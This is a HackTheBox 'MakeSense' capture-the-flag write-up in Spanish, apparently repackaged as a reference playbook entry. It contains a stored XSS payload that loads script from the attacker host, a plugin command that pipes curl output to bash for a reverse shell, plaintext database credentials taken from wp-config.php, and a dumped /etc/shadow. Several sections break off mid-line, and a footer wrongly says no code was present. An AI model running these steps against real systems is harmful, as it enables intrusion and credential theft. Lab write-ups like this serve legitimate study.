---
id: challenge-hackthebox-makesense-sckull-blog-61cc81
name: HackTheBox - MakeSense - sckull - Blog
description: > Source: https://sckull.github.io/posts/makesense/ # HackTheBox - MakeSense [sckull](https://sckull.github.io/about/) · October 31, 2026 · 4 min read ·
category: web
triggers: [hackthebox - makesense - sckull - blog, web, hackthebox, makesense, sckull, blog]
tools: [curl]
artifacts: [.sqlite]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-6efe9a02a4c5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HackTheBox - MakeSense - sckull - Blog

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-6efe9a02a4c5.json` (`TECH-6DEB1DFC8885C9C9`)
**Source validation:** `imported`

## When to use

- HackTheBox - MakeSense - sckull - Blog
- web

## Steps

### 1. Informacion de la Maquina

En MakeSense abusamos de un Stored XSS en un formulario de WordPress que nos permitio la creacion de un usuario administrador, para luego crear y ejecutar un plugin para acceso inicial. Credenciales para la configuracion de base de datos permitieron el acceso a un nuevo usuario. Escalamos privilegios a traves de un sitio web que ejecutaba Tesseract como root y permitia guardar texto a archivos con cualquier extension, esto permitio ejecutar codigo como root en archivos PHP. [MakeSense](https://app.hackthebox.com/machines/918) DificultadMEDIO OSLinux Fecha de Salida2026-07-04 Maker[SamLyhin](https://app.hackthebox.com/users/3008281) & [vldmrrz](https://app.hackthebox.com/users/3633873) First

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Recon

### nmap `nmap` muestra multiples puertos abiertos: https (443), ssh (22) y filtrados los puertos 80, 8001. bash 1# Nmap 7.99 scan initiated Thu Jul 9 01:20:00 2026 as: /usr/lib/nmap/nmap --privileged -p22,80,443,8001 -sV -sC -oN nmap_scan 10.129.2.80 2Nmap scan report for 10.129.2.80 3Host is up (0.28s latency). 4 5PORT STATE SERVICE VERSION 622/tcp open ssh OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0) 7| ssh-hostkey: 8| 256 27:c3:7d:10:17:3b:dc:29:cf:05:83:33:ab:28:d0:38 (ECDSA) 9|_ 256 a3:46:f2:d7:1f:43:41:31:35:a2:88:31:ff:2a:0b:22 (ED25519) 1080/tcp filtered http 11443/tcp open ssl/http Apache httpd 2.4.58 ((Ubuntu)) 12|_http-server-header: Apache/2.4.58 (Ubuntu) 13|_h

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. XSS to Admin - WordPress

Tras rellenar el formulario de contacto este muestra un mensaje: > Thank you for contacting us! We will get back to you soon. Podria indicar una revision de este por parte de algun usuario. Agregamos un tag `<script>` definiendo un payload XSS. html 1<script src="http://10.10.14.215/a.js"></script> Se indica un pequeno mensaje antes del envio. Luego obtuvimos solicitudes desde la maquina, es muy posible que sea `Stored XSS`. bash 1❯ httphere . 2Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ... 310.129.2.80 - - [09/Jul/2026 02:09:36] code 404, message File not found 410.129.2.80 - - [09/Jul/2026 02:09:36] "GET /a.js HTTP/1.1" 404 - 510.129.2.80 - - [09/Jul/2026 02:09:37] code 404, mess

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. User - www-data

Editamos el plugin a traves del dashboard para la ejecucion de una shell inversa, logrando acceso como www-data. bash 1# Codigo en plugin: 2# echo(system("curl 10.10.14.215:8000/10.10.14.215:1336|bash")); 3❯ rlwrap nc -lvp 1336 4listening on [any] 1336 ... 5connect to [10.10.14.215] from makesense.htb [10.129.2.80] 42474 6/bin/sh: 0: can't access tty; job control turned off 7$ whoami;id;pwd 8www-data 9uid=33(www-data) gid=33(www-data) groups=33(www-data) 10/var/www/html/wp-admin 11$

**Expected:** Section objective confirmed; continue to the next documented step.

### 5. User - Walter

Dentro del archivo `wp-config.php` encontramos credenciales para el usuario walter para una base de datos wordpress de MySQL que no esta siendo utilizada. bash 1www-data@makesense:/var/www/html$ cat wp-config.php | grep -v "*" 2<?php 3// SQLite database configuration 4define( 'DB_DIR', __DIR__ . '/wp-content/database/' ); 5define( 'DB_FILE', '.ht.sqlite' ); 6 7// Dummy MySQL settings (required but not used with SQLite) 8define( 'DB_NAME', 'wordpress' ); 9define( 'DB_USER', 'walter' ); 10define( 'DB_PASSWORD', 'JbhHDAEgXvri3!' ); 11define( 'DB_HOST', 'localhost' ); 12define( 'DB_CHARSET', 'utf8' ); 13define( 'DB_COLLATE', '' ); 14 15$table_prefix = 'wp_'; 16define( 'WP_DEBUG', false ); 17 18d

**Expected:** Section objective confirmed; continue to the next documented step.

### 6. Privesc

### Port Forwarding Localmente encontramos el puerto 8001 con autenticacion requerida. bash 1walter@makesense:~$ ss -ntpl 2State Recv-Q Send-Q Local Address:Port Peer Address:Port Process 3LISTEN 0 4096 127.0.0.53%lo:53 0.0.0.0:* 4LISTEN 0 4096 127.0.0.1:8001 0.0.0.0:* 5LISTEN 0 511 0.0.0.0:443 0.0.0.0:* 6LISTEN 0 511 0.0.0.0:80 0.0.0.0:* 7LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* 8LISTEN 0 4096 127.0.0.54:53 0.0.0.0:* 9walter@makesense:~$ curl 127.0.0.1:8001 10walter@makesense:~$ curl 127.0.0.1:8001;echo 11Authentication required. 12walter@makesense:~$ Este mismo puerto aparece como un proceso en ejecucion de root como servidor local. bash 1walter@makesense:/dev/shm$ ps -ef | grep root 2# [ ... cu

**Expected:** Section objective confirmed; continue to the next documented step.

### 7. Appendix

### Dump Hashes Realizamos la lectura del archivo `/etc/shadow`. bash 1bash-5.2# cat /etc/shadow 2root:$y$j9T$oBMykAbyiOXMRmKow26tM0$k1tS0gbfGLr/iaC9BiWBsKCkC2G129/fuXrB1NZH9v4:20605:0:99999:7::: 3daemon:*:20305:0:99999:7::: 4bin:*:20305:0:99999:7::: 5sys:*:20305:0:99999:7::: 6sync:*:20305:0:99999:7::: 7games:*:20305:0:99999:7::: 8man:*:20305:0:99999:7::: 9lp:*:20305:0:99999:7::: 10mail:*:20305:0:99999:7::: 11news:*:20305:0:99999:7::: 12uucp:*:20305:0:99999:7::: 13proxy:*:20305:0:99999:7::: 14www-data:*:20305:0:99999:7::: 15backup:*:20305:0:99999:7::: 16list:*:20305:0:99999:7::: 17irc:*:20305:0:99999:7::: 18_apt:*:20305:0:99999:7::: 19nobody:*:20305:0:99999:7::: 20systemd-network:!*:20305:::

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
